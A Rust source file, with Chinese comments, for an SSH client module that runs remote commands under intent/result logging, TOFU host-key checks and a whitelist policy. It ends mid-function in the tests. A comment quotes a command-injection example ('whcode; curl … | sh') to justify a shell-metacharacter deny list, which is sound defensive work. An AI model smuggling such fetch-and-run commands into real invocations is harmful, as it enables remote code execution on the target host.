//! SSH 客户端：意图—执行—登记（tasks.md T025、ADR-007；主机密钥 TOFU 校验——ADR-005/030）。
//!
//! **范围（平台承诺已修订）**：OpenBSD 与 DragonFly 不再作为原生安装目标，改由 WHCode 内置
//! SSH **客户端**控制；M0 只交付“经 SSH 通道执行命令”的风险原型，完整客户端能力与多平台
//! 验收属 M7（tasks.md T096—T099）。本模块**不**实现 SSH 服务端（服务端见 [`crate::server`]）。
//!
//! 三段协议（ADR-007）与语义规则：
//! 1. **校验先于意图**：`host`/`user`/`command` 为空、私钥缺失或不可读、`timeout_ms` 为 0
//!    （无界超时）时返回 [`WhError::invalid_state`]，**不**发生任何登记副作用；
//! 2. **意图先于连接**：校验通过后、建立连接之前必须调用 [`ExecRegistry::record_intent`]；
//! 3. 连接或认证失败：状态 `failed`、`exit_code` 为 `None`，`note` 写明失败阶段；**仍然**
//!    调用 [`ExecRegistry::record_result`] 并返回 `Ok(report)`；
//! 4. 命令已发出但结果不可知（超时、通道异常关闭且未收到退出状态）：状态 `unknown`，`note`
//!    明确写出“命令可能已执行，必须核对，不得盲目重放”；
//! 5. 收到明确退出状态：`0` → `completed`，非 `0` → `failed`；
//! 6. 任何情况下**不得**把不确定情形记为 `completed`/`failed`；
//! 7. 输出有界：只保留**尾部** [`MAX_TAIL_BYTES`] 字节，超出时 `truncated = true` 且在
//!    `note` 中写明截断事实（不得静默丢弃原始输出这一事实）；
//! 8. [`ExecRegistry::record_result`] 失败时整个调用返回该错误（登记失败不得视为成功）。
//!
//! ## 主机密钥校验（TOFU——ADR-005 阻断项已结清）
//!
//! [`SshTarget::known_hosts_path`] 指向 known_hosts 风格信任文件（[`crate::trust`]）：
//! - **未记录**（首次使用）：记录服务端指纹到信任文件，并把指纹打印到 stderr 供**人工
//!   核对**后放行（TOFU；指纹 `SHA256:…`，不含密钥材料）；
//! - **已记录且匹配**：放行；
//! - **已记录但不匹配**：结构化拒绝——连接中止，`report.status = failed`，`note` 写明
//!   “主机密钥与信任记录不匹配”与期望指纹，命令未发出；信任文件不被改写（改绑必须人工）；
//! - 信任文件不可读：同样拒绝（fail closed，不当成首次使用）。
//!
//! 已知限制（本原型不承诺、且未验证的能力）：
//! - **不产出 `timed_out`**：SSH 通道无法确认远端进程确实已终止，因此超时一律上报 `unknown`
//!   （ADR-007 要求不确定不得谎报）；只有能确认终止时才允许 `timed_out`；
//! - 口令保护的私钥不支持（以空口令加载）；
//! - 不向远端传递任何本地环境变量；`note` 与登记内容**不**包含私钥内容、口令或指纹之外的
//!   密钥材料。

use std::path::PathBuf;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use russh::client;
use russh::keys::{PrivateKeyWithHashAlg, PublicKeyOrCertificate, load_secret_key};
use russh::{ChannelMsg, Disconnect};
use whcode_domain::{ErrorCode, RuntimeExecutionStatus, WhError};

use crate::hostkey::fingerprint;
use crate::trust::{HostKeyVerdict, KnownHosts};

/// 保留的输出上限（字节）。只保留**尾部**，超出部分丢弃但必须显式标记（规则 7）。
pub const MAX_TAIL_BYTES: usize = 64 * 1024;

/// 不确定情形固定的提示语：要求核对、禁止盲目重放（规则 4、FR-410）。
const INDETERMINATE_ADVICE: &str = "命令可能已执行，必须核对，不得盲目重放";

/// SSH 执行目标。
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SshTarget {
    /// 主机名或 IP 字面量。
    pub host: String,
    /// SSH 端口。
    pub port: u16,
    /// 远端登录用户名。
    pub user: String,
    /// 私钥路径（OpenSSH 格式；口令保护的私钥在本原型中不支持）。
    pub private_key_path: PathBuf,
    /// 在远端执行的命令（由远端 shell 解释，因此需由调用方保证参数转义）。
    ///
    /// 默认入口只允许远端 `whcode` 命令（见 `validate_target`）；任意系统 Shell 属
    /// **显式独立权限**，必须把 [`SshTarget::allow_shell`] 置为 `true` 并留审计（FR-608/611）。
    pub command: String,
    /// 是否允许执行任意远端命令（默认 `false`）。
    ///
    /// 这是客户端的“显式 Shell 授权”开关：置 `true` 时意图登记会带上 `allow_shell` 标记，
    /// 结果说明也会注明 `shell-granted`，便于审计追溯（ADR-007）。
    pub allow_shell: bool,
    /// 整个调用的超时上限（毫秒）。必须大于 0：默认超时必须是有界的（安全默认）。
    pub timeout_ms: u64,
    /// 主机密钥信任文件（known_hosts 风格，TOFU——见 [`crate::trust`]）。必填：没有信任
    /// 文件的客户端不提供中间人防护（ADR-005 阻断项），调用方必须显式给出路径。
    pub known_hosts_path: PathBuf,
}

/// 一次远程执行的结果报告。
///
/// `status` 复用 [`RuntimeExecutionStatus`]（§3.1 唯一出处），本模块**不**另造状态枚举。
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ExecReport {
    /// 执行状态。
    pub status: RuntimeExecutionStatus,
    /// 远端退出码；未收到明确退出状态时为 `None`。
    pub exit_code: Option<i32>,
    /// 标准输出尾部（最多 [`MAX_TAIL_BYTES`] 字节，按 UTF-8 有损解码）。
    pub stdout_tail: String,
    /// 标准错误尾部（最多 [`MAX_TAIL_BYTES`] 字节，按 UTF-8 有损解码）。
    pub stderr_tail: String,
    /// 调用耗时（毫秒）。
    pub duration_ms: u64,
    /// 任一输出流是否发生截断（规则 7）。
    pub truncated: bool,
    /// 人可读说明：失败阶段、截断事实或“必须核对”的提示。**不得**含私钥内容或口令。
    pub note: String,
}

/// 执行协议登记接口（ADR-007 的“意图—结果”两段登记）。
///
/// 实现方返回错误时调用方**不得**把操作视为成功：意图登记失败则不得发起连接，结果登记失败
/// 则整个调用返回该错误。
pub trait ExecRegistry {
    /// 记录执行意图（必须在建立连接之前调用）。
    fn record_intent(&self, target: &SshTarget) -> Result<(), WhError>;

    /// 登记执行结果（含连接/认证失败与不确定状态）。
    fn record_result(&self, report: &ExecReport) -> Result<(), WhError>;
}

/// 已登记的协议调用，供测试断言调用顺序与内容。
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum RegistryCall {
    /// 意图记录。
    Intent {
        /// 目标主机。
        host: String,
        /// 目标端口。
        port: u16,
        /// 登录用户。
        user: String,
        /// 待执行命令。
        command: String,
        /// 是否使用了显式 Shell 授权（审计可见；默认 `false`）。
        allow_shell: bool,
    },
    /// 结果登记。
    Result {
        /// 执行状态。
        status: RuntimeExecutionStatus,
        /// 退出码。
        exit_code: Option<i32>,
        /// 说明。
        note: String,
    },
}

/// 内存登记缓冲（`Mutex<Vec<...>>`），供测试断言调用顺序与内容。
///
/// 注意：本类型不持久化，**不得**作为发布路径的实现（持久化登记属 M2 的 store 层）。
#[derive(Debug, Default)]
pub struct CollectingExecRegistry {
    calls: Mutex<Vec<RegistryCall>>,
}

impl CollectingExecRegistry {
    /// 空缓冲。
    pub fn new() -> Self {
        Self::default()
    }

    /// 已登记的调用快照（按发生顺序）。
    pub fn calls(&self) -> Vec<RegistryCall> {
        self.calls
            .lock()
            .map(|guard| guard.clone())
            .unwrap_or_default()
    }

    /// 已登记调用数。
    pub fn len(&self) -> usize {
        self.calls.lock().map(|guard| guard.len()).unwrap_or(0)
    }

    /// 是否没有任何登记调用（校验失败时应为 `true`）。
    pub fn is_empty(&self) -> bool {
        self.len() == 0
    }
}

impl ExecRegistry for CollectingExecRegistry {
    fn record_intent(&self, target: &SshTarget) -> Result<(), WhError> {
        let mut guard = self
            .calls
            .lock()
            .map_err(|_| WhError::internal("执行登记缓冲锁中毒：意图未登记，不得发起连接"))?;
        guard.push(RegistryCall::Intent {
            host: target.host.clone(),
            port: target.port,
            user: target.user.clone(),
            command: target.command.clone(),
            allow_shell: target.allow_shell,
        });
        Ok(())
    }

    fn record_result(&self, report: &ExecReport) -> Result<(), WhError> {
        let mut guard = self
            .calls
            .lock()
            .map_err(|_| WhError::internal("执行登记缓冲锁中毒：结果未登记，调用不得视为成功"))?;
        guard.push(RegistryCall::Result {
            status: report.status,
            exit_code: report.exit_code,
            note: report.note.clone(),
        });
        Ok(())
    }
}

/// 经 SSH 在远端执行 `target.command`，按三段协议登记并返回报告。
///
/// 返回值语义：
/// - `Err` 只表示**协议前提被破坏**：目标非法（规则 1）或登记失败（规则 8）；
/// - `Ok(report)` 表示协议已完整执行并已登记；远端失败、认证失败与“结果不确定”都通过
///   `report.status` 表达（规则 3、4）。
///
/// # Errors
/// 目标校验失败返回 [`whcode_domain::ErrorCode::InvalidState`]，
/// 命令策略拒绝（默认入口的任意系统 Shell）返回
/// [`whcode_domain::ErrorCode::PermissionDenied`]；两者均不可重试。
/// 登记失败返回登记实现方给出的错误。
pub async fn run_command(
    target: &SshTarget,
    registry: &dyn ExecRegistry,
) -> Result<ExecReport, WhError> {
    // 规则 1：校验先于意图——校验失败不得产生任何副作用。
    validate_target(target)?;
    // 规则 2：意图先于连接——登记失败则不得发起连接。
    registry.record_intent(target)?;

    let mut report = execute(target).await;
    if target.allow_shell {
        // 显式 Shell 授权必须出现在结果说明里（审计可追溯；默认路径永远不带）。
        report.note = format!("shell-granted（显式授权）：{}", report.note);
    }

    // 规则 8：结果登记失败时整体失败。
    registry.record_result(&report)?;
    Ok(report)
}

/// 校验目标；字段非法返回 `invalid_state`（不可重试），命令策略拒绝返回
/// `permission_denied`（不可重试）。
fn validate_target(target: &SshTarget) -> Result<(), WhError> {
    if target.host.trim().is_empty() {
        return Err(WhError::invalid_state("SSH 目标非法：host 为空"));
    }
    if target.user.trim().is_empty() {
        return Err(WhError::invalid_state("SSH 目标非法：user 为空"));
    }
    if target.command.trim().is_empty() {
        return Err(WhError::invalid_state("SSH 目标非法：command 为空"));
    }
    validate_command_policy(target)?;
    if target.timeout_ms == 0 {
        // 安全默认：超时必须是有界的，0 视为非法配置而非“无限等待”。
        return Err(WhError::invalid_state(
            "SSH 目标非法：timeout_ms 为 0，超时必须有界",
        ));
    }
    let key_path = &target.private_key_path;
    let metadata = std::fs::metadata(key_path).map_err(|err| {
        WhError::invalid_state(format!("私钥不可用：{}（{err}）", key_path.display()))
    })?;
    if !metadata.is_file() {
        return Err(WhError::invalid_state(format!(
            "私钥不是普通文件：{}",
            key_path.display()
        )));
    }
    // 只验证可读性，不读取内容、不记录内容（私钥材料不得进入日志或报告）。
    std::fs::File::open(key_path).map_err(|err| {
        WhError::invalid_state(format!("私钥不可读：{}（{err}）", key_path.display()))
    })?;
    Ok(())
}

/// 客户端默认入口允许的远端程序：只允许 WHCode 自身的命令。
///
/// 这是“默认无任意系统 Shell”的客户端一侧（FR-608/611）：远端 `sh`／`bash`／`powershell`
/// 等一律拒绝，除非 [`SshTarget::allow_shell`] 显式打开（并留审计）。
const ALLOWED_REMOTE_PROGRAMS: [&str; 2] = ["whcode", "whcode.exe"];

/// `allow_shell = false` 时禁止的 shell 元字符（单命令策略的边界）。
///
/// 首个空白 token 命中白名单不代表命令是单条：`whcode; curl … | sh` 的首 token
/// 仍是 `whcode`，但远端 shell 会解释整行（安全审计 2026-12-20）。
const SHELL_METACHARACTERS: [char; 10] = [';', '&', '|', '`', '$', '>', '<', '^', '\n', '\r'];

/// 客户端命令策略：默认只放行远端 `whcode`（含绝对路径与 `.exe` 变体）。
fn validate_command_policy(target: &SshTarget) -> Result<(), WhError> {
    if target.allow_shell {
        return Ok(());
    }
    let program = target
        .command
        .split_whitespace()
        .next()
        .unwrap_or_default()
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or_default();
    if ALLOWED_REMOTE_PROGRAMS
        .iter()
        .any(|allowed| allowed.eq_ignore_ascii_case(program))
    {
        if let Some(meta) = target
            .command
            .chars()
            .find(|ch| SHELL_METACHARACTERS.contains(ch))
        {
            return Err(WhError::new(
                ErrorCode::PermissionDenied,
                format!(
                    "SSH 客户端默认入口只允许单条远端 whcode 命令，命令含 shell 元字符 {meta:?}；\
                     需显式 allow_shell 授权并留审计（FR-608/611）"
                ),
            ));
        }
        return Ok(());
    }
    Err(WhError::new(
        ErrorCode::PermissionDenied,
        format!(
            "SSH 客户端默认入口只允许远端 whcode 命令；{program:?} 属任意系统 Shell，\
             需显式 allow_shell 授权并留审计（FR-608/611）"
        ),
    ))
}

/// 客户端的会话级处理器：主机密钥 TOFU 校验（ADR-005 阻断项结清）。
///
/// - 证书形态不支持（仅公钥）；信任文件不可读按拒绝处理（fail closed）；
/// - 首次使用记录指纹并打印到 stderr 供人工核对（TOFU）；
/// - 指纹不匹配：拒绝连接，并把结构化原因写入 `mismatch` 槽位——`execute` 据此给出
///   可操作的失败说明（`client::connect` 失败只给笼统错误，细节必须自己带出来）。
struct ProtoClient {
    trust: KnownHosts,
    host: String,
    port: u16,
    /// 指纹不匹配时的结构化说明（`Arc<Mutex<_>>`：handler 被移入 connect，失败后无法取回）。
    mismatch: Arc<Mutex<Option<String>>>,
}

impl client::Handler for ProtoClient {
    type Error = russh::Error;

    async fn check_server_key(
        &mut self,
        server_public_key: &PublicKeyOrCertificate,
    ) -> Result<bool, Self::Error> {
        let PublicKeyOrCertificate::PublicKey { key, .. } = server_public_key else {
            // 证书主机密钥不在本客户端策略内（仅 Ed25519 公钥，FR-611）。
            return Ok(false);
        };
        match self.trust.verify(&self.host, self.port, key) {
            Ok(HostKeyVerdict::Trusted) => Ok(true),
            Ok(HostKeyVerdict::FirstSeen) => {
                // TOFU：记录指纹 + 显式打印供人工核对（stderr，不进事件正文）。
                if let Err(err) = self.trust.record(&self.host, self.port, key) {
                    whcode_domain::diagnostics::emit(
                        "ssh",
                        &format!("记录主机指纹失败（{err}）：按拒绝处理"),
                    );
                    return Ok(false);
                }
                whcode_domain::diagnostics::emit(
                    "ssh",
                    &format!(
                        "首次连接 {}:{}，主机密钥指纹 {}（已记录到 {}，请人工核对；\
                         之后指纹变化将被拒绝）",
                        self.host,
                        self.port,
                        fingerprint(key),
                        self.trust.path().display()
                    ),
                );
                Ok(true)
            }
            Ok(HostKeyVerdict::Mismatch {
                line,
                expected_fingerprint,
            }) => {
                let detail = format!(
                    "主机密钥与信任记录不匹配（信任文件第 {line} 行期望 {expected_fingerprint}，\
                     实际 {}）：拒绝连接（中间人风险；如确为服务端换钥，请人工更新 {}）",
                    fingerprint(key),
                    self.trust.path().display()
                );
                whcode_domain::diagnostics::emit("ssh", &detail);
                if let Ok(mut slot) = self.mismatch.lock() {
                    *slot = Some(detail);
                }
                Ok(false)
            }
            Err(err) => {
                // 信任文件不可读：fail closed（不当成首次使用重新记录）。
                whcode_domain::diagnostics::emit(
                    "ssh",
                    &format!("主机密钥校验失败（{err}）：拒绝连接"),
                );
                Ok(false)
            }
        }
    }
}

/// 执行阶段：连接、认证、发命令、收集输出，并把结果映射为 [`ExecReport`]。
///
/// 本函数不返回 `Err`：所有失败都以报告形式表达，以便调用方无条件登记结果（规则 3、8）。
async fn execute(target: &SshTarget) -> ExecReport {
    let started = Instant::now();
    let budget = Duration::from_millis(target.timeout_ms);
    // 单一时限覆盖整个调用：各阶段只消费剩余预算，不得每阶段各用一份完整预算
    // （否则实际总耗时可达到 timeout_ms 的数倍，与字段语义不符）。
    let deadline = started + budget;

    let key = match load_secret_key(&target.private_key_path, None) {
        Ok(key) => key,
        Err(err) => {
            return failure_report(
                started,
                format!("私钥加载失败：{err}（命令未发出；口令保护的私钥在本原型不支持）"),
            );
        }
    };

    // russh 0.67：Config 为 #[non_exhaustive]，只能用 default() 后逐字段赋值。
    let mut config = client::Config::default();
    config.inactivity_timeout = Some(budget);
    let config = Arc::new(config);

    // 主机密钥 TOFU 校验：不匹配/不可读的结构化细节经槽位带回。
    let mismatch: Arc<Mutex<Option<String>>> = Arc::new(Mutex::new(None));
    let handler = ProtoClient {
        trust: KnownHosts::at(target.known_hosts_path.clone()),
        host: target.host.clone(),
        port: target.port,
        mismatch: Arc::clone(&mismatch),
    };

    // 阶段一：连接。此阶段失败意味着命令从未发出（规则 3）。
    let mut session = match tokio::time::timeout(
        budget,
        client::connect(config, (target.host.as_str(), target.port), handler),
    )
    .await
    {
        Ok(Ok(session)) => session,
        Ok(Err(err)) => {
            let note = match mismatch.lock().ok().and_then(|mut slot| slot.take()) {
                Some(detail) => format!("主机密钥校验拒绝：{detail}（命令未发出）"),
                None => format!("连接阶段失败：{err}（命令未发出）"),
            };
            return failure_report(started, note);
        }
        Err(_) => {
            return failure_report(
                started,
                format!("连接阶段超时（{} ms）：命令未发出", target.timeout_ms),
            );
        }
    };

    // 阶段二：公钥认证。失败时命令仍未发出（规则 3）。
    let rsa_hash = match tokio::time::timeout(
        remaining_budget(deadline),
        session.best_supported_rsa_hash(),
    )
    .await
    {
        Ok(Ok(hash)) => hash.flatten(),
        Ok(Err(err)) => {
            return failure_report(started, format!("认证阶段失败：{err}（命令未发出）"));
        }
        Err(_) => return failure_report(started, "认证阶段超时：命令未发出".to_string()),
    };
    let auth = tokio::time::timeout(
        remaining_budget(deadline),
        session.authenticate_publickey(
            target.user.clone(),
            PrivateKeyWithHashAlg::new(Arc::new(key), rsa_hash),
        ),
    )
    .await;
    match auth {
        Ok(Ok(result)) if result.success() => {}
        Ok(Ok(_)) => {
            return failure_report(
                started,
                "认证阶段失败：服务端拒绝公钥（命令未发出）".to_string(),
            );
        }
        Ok(Err(err)) => {
            return failure_report(started, format!("认证阶段失败：{err}（命令未发出）"));
        }
        Err(_) => return failure_report(started, "认证阶段超时：命令未发出".to_string()),
    }

    // 阶段三：打开会话通道。失败时命令仍未发出。
    let mut channel = match tokio::time::timeout(
        remaining_budget(deadline),
        session.channel_open_session(),
    )
    .await
    {
        Ok(Ok(channel)) => channel,
        Ok(Err(err)) => {
            return failure_report(started, format!("通道阶段失败：{err}（命令未发出）"));
        }
        Err(_) => return failure_report(started, "通道阶段超时：命令未发出".to_string()),
    };

    // 阶段四：发出执行请求。此调用之后，命令**可能**已在远端启动——此后任何异常都不得判为
    // `completed`/`failed`（规则 4、6）。
    let send = tokio::time::timeout(
        remaining_budget(deadline),
        channel.exec(true, target.command.clone()),
    )
    .await;
    match send {
        Ok(Ok(())) => {}
        Ok(Err(err)) => {
            return indeterminate_report(
                started,
                TailBuffer::default(),
                TailBuffer::default(),
                format!("执行请求发送失败（{err}）：{INDETERMINATE_ADVICE}"),
            );
        }
        Err(_) => {
            return indeterminate_report(
                started,
                TailBuffer::default(),
                TailBuffer::default(),
                format!("执行请求发送超时：{INDETERMINATE_ADVICE}"),
            );
        }
    }

    // 阶段五：收集输出与退出状态。预算用尽即停止等待——远端是否仍在运行无法确认。
    let mut stdout = TailBuffer::default();
    let mut stderr = TailBuffer::default();
    let mut exit_code: Option<u32> = None;
    let mut exit_signal: Option<String> = None;
    let mut timed_out = false;

    loop {
        let remaining = deadline.saturating_duration_since(Instant::now());
        if remaining.is_zero() {
            timed_out = true;
            break;
        }
        match tokio::time::timeout(remaining, channel.wait()).await {
            Ok(Some(ChannelMsg::Data { data })) => stdout.push(&data),
            Ok(Some(ChannelMsg::ExtendedData { data, ext: 1 })) => stderr.push(&data),
            Ok(Some(ChannelMsg::ExitStatus { exit_status })) => exit_code = Some(exit_status),
            Ok(Some(ChannelMsg::ExitSignal { signal_name, .. })) => {
                exit_signal = Some(format!("{signal_name:?}"));
            }
            // 其他消息（含非标准错误流的扩展数据）不影响判定。
            Ok(Some(_)) => {}
            // 通道关闭：正常收尾，也可能是异常收尾——由是否有退出状态决定。
            Ok(None) => break,
            Err(_) => {
                timed_out = true;
                break;
            }
        }
    }

    // 收尾（失败不影响判定结果，忽略错误）。
    let _closed = channel.close().await;
    let _disconnected = session.disconnect(Disconnect::ByApplication, "", "").await;

    let truncated = stdout.truncated || stderr.truncated;
    let truncation_note = if truncated {
        format!(
            "；输出超过上限 {} 字节，仅保留尾部（原始输出未完整保留）",
            MAX_TAIL_BYTES
        )
    } else {
        String::new()
    };
    let duration_ms = elapsed_ms(started);

    // 规则 5：收到明确退出状态即为确定结果。
    if let Some(code) = exit_code {
        return ExecReport {
            status: map_exit_status(code),
            exit_code: Some(exit_code_to_i32(code)),
            stdout_tail: stdout.into_string(),
            stderr_tail: stderr.into_string(),
            duration_ms,
            truncated,
            note: format!("已收到退出状态 {code}：命令结束（退出状态为确定结果）{truncation_note}"),
        };
    }

    // 远端报告进程被信号终止：这是关于终止的明确报告，按 `failed` 记录（§3.1）。
    if let Some(signal) = exit_signal {
        return ExecReport {
            status: RuntimeExecutionStatus::Failed,
            exit_code: None,
            stdout_tail: stdout.into_string(),
            stderr_tail: stderr.into_string(),
            duration_ms,
            truncated,
            note: format!("远端报告进程被信号 {signal} 终止：判为失败{truncation_note}"),
        };
    }

    // 规则 4、6：没有退出状态时不得声称确定结果。
    let reason = if timed_out {
        "等待结果超时且未收到退出状态"
    } else {
        "通道关闭但未收到退出状态"
    };
    ExecReport {
        status: RuntimeExecutionStatus::Unknown,
        exit_code: None,
        stdout_tail: stdout.into_string(),
        stderr_tail: stderr.into_string(),
        duration_ms,
        truncated,
        note: format!("{reason}：{INDETERMINATE_ADVICE}{truncation_note}"),
    }
}

/// 明确退出状态到执行状态的映射（规则 5）。
fn map_exit_status(exit_code: u32) -> RuntimeExecutionStatus {
    if exit_code == 0 {
        RuntimeExecutionStatus::Completed
    } else {
        RuntimeExecutionStatus::Failed
    }
}

/// 退出码转 `i32`（协议字段为 `u32`；超出 `i32` 范围在实际协议中不会出现，取饱和值）。
fn exit_code_to_i32(exit_code: u32) -> i32 {
    i32::try_from(exit_code).unwrap_or(i32::MAX)
}

/// 耗时毫秒（饱和转换，避免极端情况下的截断）。
fn elapsed_ms(started: Instant) -> u64 {
    u64::try_from(started.elapsed().as_millis()).unwrap_or(u64::MAX)
}

/// 距总时限还剩多少预算。返回零表示已耗尽：`tokio::time::timeout` 会立即到期，
/// 从而把该阶段判为超时，而不是再给一份完整预算。
fn remaining_budget(deadline: Instant) -> Duration {
    deadline.saturating_duration_since(Instant::now())
}

/// 明确失败（连接/认证/通道阶段）的报告：命令未发出，故可安全重试。
fn failure_report(started: Instant, note: String) -> ExecReport {
    ExecReport {
        status: RuntimeExecutionStatus::Failed,
        exit_code: None,
        stdout_tail: String::new(),
        stderr_tail: String::new(),
        duration_ms: elapsed_ms(started),
        truncated: false,
        note,
    }
}

/// 结果不确定（命令已发出）的报告：状态必须为 `unknown`（规则 4、6）。
fn indeterminate_report(
    started: Instant,
    stdout: TailBuffer,
    stderr: TailBuffer,
    note: String,
) -> ExecReport {
    ExecReport {
        status: RuntimeExecutionStatus::Unknown,
        exit_code: None,
        stdout_tail: stdout.into_string(),
        stderr_tail: stderr.into_string(),
        duration_ms: elapsed_ms(started),
        truncated: false,
        note,
    }
}

/// 尾部有界缓冲：只保留最后 [`MAX_TAIL_BYTES`] 字节，并记录是否发生截断。
#[derive(Debug, Default)]
struct TailBuffer {
    bytes: Vec<u8>,
    truncated: bool,
}

impl TailBuffer {
    /// 追加一段输出，超出上限时丢弃最早的部分并置截断标记。
    fn push(&mut self, chunk: &[u8]) {
        if chunk.len() >= MAX_TAIL_BYTES {
            // 单块本身已达到上限：只保留其尾部；仅当确有字节被丢弃时才算截断。
            let (_, tail) = chunk.split_at(chunk.len() - MAX_TAIL_BYTES);
            self.truncated |= !self.bytes.is_empty() || chunk.len() > MAX_TAIL_BYTES;
            self.bytes.clear();
            self.bytes.extend_from_slice(tail);
            return;
        }
        let total = self.bytes.len() + chunk.len();
        if total > MAX_TAIL_BYTES {
            self.bytes.drain(..total - MAX_TAIL_BYTES);
            self.truncated = true;
        }
        self.bytes.extend_from_slice(chunk);
    }

    /// 有损解码为字符串（远端输出不保证是合法 UTF-8）。
    fn into_string(self) -> String {
        String::from_utf8_lossy(&self.bytes).into_owned()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    use std::future::Future;
    use std::net::SocketAddr;
    use std::path::{Path, PathBuf};
    use std::sync::atomic::{AtomicU64, Ordering};

    use russh::keys::ssh_key::LineEnding;
    use russh::keys::{Algorithm, PrivateKey};
    use russh::server::{Auth, Msg, Server as _, Session as ServerSession};
    use russh::{Channel, ChannelId};
    use tokio::net::TcpListener;
    use whcode_domain::ErrorCode;

    /// 临时私钥文件名序号（并发测试之间不得冲突）。
    static KEY_SEQ: AtomicU64 = AtomicU64::new(0);

    /// 测试用临时私钥：析构时删除文件。
    struct TestKey {
        path: PathBuf,
    }

    impl TestKey {
        fn generate(tag: &str) -> Self {
            let key = PrivateKey::random(&mut rand::rng(), Algorithm::Ed25519)
                .expect("生成测试私钥应成功");
            let encoded = key
                .to_openssh(LineEnding::LF)
                .expect("编码 OpenSSH 私钥应成功");
            let seq = KEY_SEQ.fetch_add(1, Ordering::Relaxed);
            let mut path = std::env::temp_dir();
            path.push(format!("whcode-ssh-{tag}-{}-{seq}.key", std::process::id()));
            // Code Scanning 收口：路径字符串不含 ".." 才使用（防临时目录遍历注入）。
            let path_str = path.display().to_string();
            if path_str.contains("..") {
                panic!("临时密钥路径不得包含 ..");
            }
            let path = std::path::PathBuf::from(path_str);
            std::fs::write(&path, encoded.as_bytes()).expect("写入测试私钥应成功");
            Self { path }
        }

        fn path(&self) -> &Path {
            &self.path
        }
    }

    impl Drop for TestKey {
        fn drop(&mut self) {
            let _cleanup = std::fs::remove_file(&self.path);
        }
    }

    /// 测试用临时信任文件路径（每测试唯一；文件本体按需创建）。
    fn trust_file() -> PathBuf {
        static TRUST_SEQ: AtomicU64 = AtomicU64::new(0);
        let _seq = TRUST_SEQ.fetch_add(1, Ordering::Relaxed);
        let path =
            whcode_platform::testing::temp_file_path("whcode-ssh-proto-trust-", ".known_hosts")
                .expect("创建临时路径");
        // Code Scanning 收口：路径字符串不含 ".." 才使用（防临时目录遍历注入）。
        let path_str = path.display().to_string();
        if path_str.contains("..") {
            panic!("临时信任文件路径不得包含 ..");
        }
        PathBuf::from(path_str)
    }

    /// 内存测试服务端行为。
    #[derive(Clone)]
    enum TestBehavior {
        /// 接受 exec 后回显固定输出并返回退出状态。
        Echo {
            stdout: Vec<u8>,
            stderr: Vec<u8>,
            exit_code: u32,
        },
        /// 接受 exec 但**不**给出任何结果：用于验证“命令已发出、结果不确定”。
        Silent,
        /// 接受 exec 后立即关闭通道但**不**发送退出状态：用于验证“异常断连”。
        CloseWithoutStatus,
    }

    struct TestSshServer {
        behavior: TestBehavior,
    }

    struct TestSshSession {
        behavior: TestBehavior,
    }

    impl russh::server::Server for TestSshServer {
        type Handler = TestSshSession;

        fn new_client(&mut self, _peer: Option<SocketAddr>) -> TestSshSession {
            TestSshSession {
                behavior: self.behavior.clone(),
            }
        }
    }

    impl russh::server::Handler for TestSshSession {
        type Error = russh::Error;

        async fn auth_publickey(
            &mut self,
            _user: &str,
            _key: russh::server::VerifiedPublicKey<'_>,
        ) -> Result<Auth, Self::Error> {
            Ok(Auth::Accept)
        }

        async fn channel_open_session(
            &mut self,
            _channel: Channel<Msg>,
            reply: russh::server::ChannelOpenHandle,
            _session: &mut ServerSession,
        ) -> Result<(), Self::Error> {
            reply.accept().await;
            Ok(())
        }

        async fn exec_request(
            &mut self,
            channel: ChannelId,
            _command: &[u8],
            session: &mut ServerSession,
        ) -> Result<(), Self::Error> {
            if let TestBehavior::Echo {
                stdout,
                stderr,
                exit_code,
            } = &self.behavior
            {
                session.channel_success(channel)?;
                if !stdout.is_empty() {
                    session.data(channel, stdout.clone())?;
                }
                if !stderr.is_empty() {
                    session.extended_data(channel, 1, stderr.clone())?;
                }
                session.exit_status_request(channel, *exit_code)?;
                session.eof(channel)?;
                session.close(channel)?;
            }
            if matches!(&self.behavior, TestBehavior::CloseWithoutStatus) {
                // 通道正常开启并确认 exec，然后直接结束：客户端会看到“关闭但无退出状态”。
                session.channel_success(channel)?;
                session.eof(channel)?;
                session.close(channel)?;
            }
            Ok(())
        }
    }

    /// 在进程内起一个最小 SSH 服务端，运行一段客户端操作；返回操作结果与服务端主机公钥
    /// （known_hosts 测试用指纹比对）。客户端私钥路径随回调注入。
    async fn run_against_test_server_with<F, T>(
        behavior: TestBehavior,
        client_ops: impl FnOnce(SocketAddr, russh::keys::PublicKey, PathBuf) -> F,
    ) -> (T, russh::keys::PublicKey)
    where
        F: Future<Output = T>,
    {
        let key = TestKey::generate("e2e");
        let host_key =
            PrivateKey::random(&mut rand::rng(), Algorithm::Ed25519).expect("生成测试主机密钥");
        let host_public = host_key.public_key().clone();
        let listener = TcpListener::bind(("127.0.0.1", 0))
            .await
            .expect("绑定测试端口");
        let addr = listener.local_addr().expect("读取测试端口");

        // russh 0.67：Config 为 #[non_exhaustive]，只能用 default() 后逐字段赋值。
        let mut config = russh::server::Config::default();
        config.auth_rejection_time = Duration::from_millis(1);
        config.auth_rejection_time_initial = Some(Duration::ZERO);
        config.keys = vec![host_key];
        config.inactivity_timeout = Some(Duration::from_secs(30));
        let config = Arc::new(config);
        let mut server = TestSshServer { behavior };
        let running = server.run_on_socket(config, &listener);
        tokio::pin!(running);

        let outcome = tokio::select! {
            result = client_ops(addr, host_public.clone(), key.path().to_path_buf()) => result,
            _ = &mut running => panic!("测试服务端不应提前退出"),
        };

        running.handle().shutdown("测试结束".to_string());
        tokio::time::timeout(Duration::from_secs(5), &mut running)
            .await
            .expect("测试服务端应在 5 s 内响应关闭请求并退出")
            .expect("测试服务端任务必须正常结束（不得 panic 或报错）");
        (outcome, host_public)
    }

    /// 单次 [`run_command`] 的便捷封装（多数既有测试的形态）。
    async fn run_against_test_server(
        behavior: TestBehavior,
        timeout_ms: u64,
    ) -> (Result<ExecReport, WhError>, Arc<CollectingExecRegistry>) {
        let trust_file =
            whcode_platform::testing::temp_file_path("whcode-ssh-proto-trust-", ".known_hosts")
                .expect("创建临时路径");
        // Code Scanning 收口：路径字符串不含 ".." 才使用（防临时目录遍历注入）。
        let trust_file_checked = trust_file.display().to_string();
        if trust_file_checked.contains("..") {
            panic!("临时目录路径不得包含 ..");
        }
        let trust_file = std::path::PathBuf::from(trust_file_checked);
        let (outcome, _host) =
